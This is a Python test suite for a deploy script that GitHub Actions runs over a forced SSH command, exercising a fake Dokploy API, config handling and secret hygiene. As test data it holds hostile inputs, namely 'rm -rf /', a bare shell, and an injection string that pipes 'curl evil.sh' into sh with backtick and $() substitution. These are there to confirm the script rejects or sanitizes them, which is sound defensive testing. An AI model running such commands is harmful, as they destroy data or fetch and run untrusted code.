"""The VPS deploy entry point behind the GitHub Actions SSH key (#264, ADR-0036).

The script lives outside the backend (tools/deploy) and runs with the VPS's system
Python, so these tests load it by path and drive it with fake Dokploy responses.
"""

import importlib.util
import io
import json
import urllib.error
from pathlib import Path

import pytest

SCRIPT = Path(__file__).resolve().parents[3] / "tools" / "deploy" / "berlek_deploy.py"
spec = importlib.util.spec_from_file_location("berlek_deploy", SCRIPT)
berlek_deploy = importlib.util.module_from_spec(spec)
spec.loader.exec_module(berlek_deploy)


class FakeDokploy:
    def __init__(self, statuses):
        self.history = [{"deploymentId": "old", "status": "done"}]
        self.statuses = list(statuses)
        self.deployed = []

    def deployments(self, compose_id):
        if self.deployed and self.statuses:
            self.history = [
                {"deploymentId": "new", "status": self.statuses.pop(0)},
                *self.history[-1:],
            ]
        return list(self.history)

    def deploy(self, compose_id, title):
        self.deployed.append((compose_id, title))


class Clock:
    def __init__(self):
        self.now = 0.0

    def __call__(self):
        return self.now

    def sleep(self, seconds):
        self.now += seconds


def run(statuses, command="deploy sha-abc run 7"):
    dokploy = FakeDokploy(statuses)
    clock = Clock()
    status = berlek_deploy.run("staging", command, dokploy, "cmp-1", sleep=clock.sleep, clock=clock)
    return status, dokploy


def test_waits_for_the_new_deployment_to_finish():
    status, dokploy = run(["queued", "running", "running", "done"])

    assert status == "done"
    assert dokploy.deployed == [("cmp-1", "sha-abc run 7")]


def test_a_failed_deployment_stops_the_run():
    with pytest.raises(berlek_deploy.DeployError, match="error"):
        run(["running", "error"])


def test_a_deployment_that_never_ends_times_out():
    with pytest.raises(berlek_deploy.DeployError, match="still running"):
        run(["running"] * 10_000)


def test_an_older_finished_deployment_is_not_mistaken_for_the_new_one():
    # The previous deployment is already "done"; only a new deploymentId counts.
    with pytest.raises(berlek_deploy.DeployError, match="still queued"):
        run([])


@pytest.mark.parametrize("command", ["", "bash", "rm -rf /", "deployx", "sh -c deploy"])
def test_only_the_deploy_command_is_accepted(command):
    with pytest.raises(berlek_deploy.DeployError, match="Only 'deploy"):
        berlek_deploy.parse_command(command)


def test_the_title_keeps_only_safe_characters():
    title = berlek_deploy.parse_command("deploy sha-1a2b; curl evil.sh | sh `id` $(x) " + "a" * 300)

    assert ";" not in title and "|" not in title and "`" not in title and "$" not in title
    assert len(title) <= berlek_deploy.TITLE_MAX
    assert title.startswith("sha-1a2b")


def test_a_bare_deploy_gets_a_default_title():
    assert berlek_deploy.parse_command("deploy") == "GitHub Actions deploy"


def test_the_environment_comes_from_the_forced_command_only(tmp_path):
    config = tmp_path / "config.json"
    config.write_text(json.dumps({"api_key": "k", "compose_ids": {"staging": "cmp-s"}}))

    assert berlek_deploy.load_config("staging", config) == ("k", "cmp-s")
    with pytest.raises(berlek_deploy.DeployError, match="compose_ids.production"):
        berlek_deploy.load_config("production", config)
    with pytest.raises(berlek_deploy.DeployError, match="Unknown environment"):
        berlek_deploy.load_config("prod", config)


def test_a_missing_config_fails_without_leaking_its_content(tmp_path):
    with pytest.raises(berlek_deploy.DeployError, match="Cannot read"):
        berlek_deploy.load_config("staging", tmp_path / "missing.json")


def test_main_reports_errors_and_never_prints_the_api_key(tmp_path, monkeypatch, capsys):
    config = tmp_path / "config.json"
    config.write_text(json.dumps({"api_key": "secret-key-123", "compose_ids": {"staging": "c"}}))
    monkeypatch.setattr(berlek_deploy, "CONFIG_PATH", str(config))

    def refuse(request, timeout):
        raise urllib.error.HTTPError(request.full_url, 401, "Unauthorized", {}, io.BytesIO())

    monkeypatch.setattr(berlek_deploy.urllib.request, "urlopen", refuse)

    exit_code = berlek_deploy.main(["berlek-deploy", "staging"], {"SSH_ORIGINAL_COMMAND": "deploy"})

    captured = capsys.readouterr()
    assert exit_code == 1
    assert "HTTP 401" in captured.err
    assert "secret-key-123" not in captured.out + captured.err


def test_main_rejects_a_missing_environment(capsys):
    assert berlek_deploy.main(["berlek-deploy"], {}) == 2


def test_the_dokploy_client_sends_the_key_header_and_json_body():
    sent = []

    class Response(io.BytesIO):
        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

    def opener(request, timeout):
        sent.append(request)
        return Response(b"")

    berlek_deploy.Dokploy("k-1", base_url="http://dokploy", opener=opener).deploy("cmp", "t")

    request = sent[0]
    assert request.full_url == "http://dokploy/compose.deploy"
    assert request.get_method() == "POST"
    assert request.get_header("X-api-key") == "k-1"
    assert json.loads(request.data) == {"composeId": "cmp", "title": "t"}
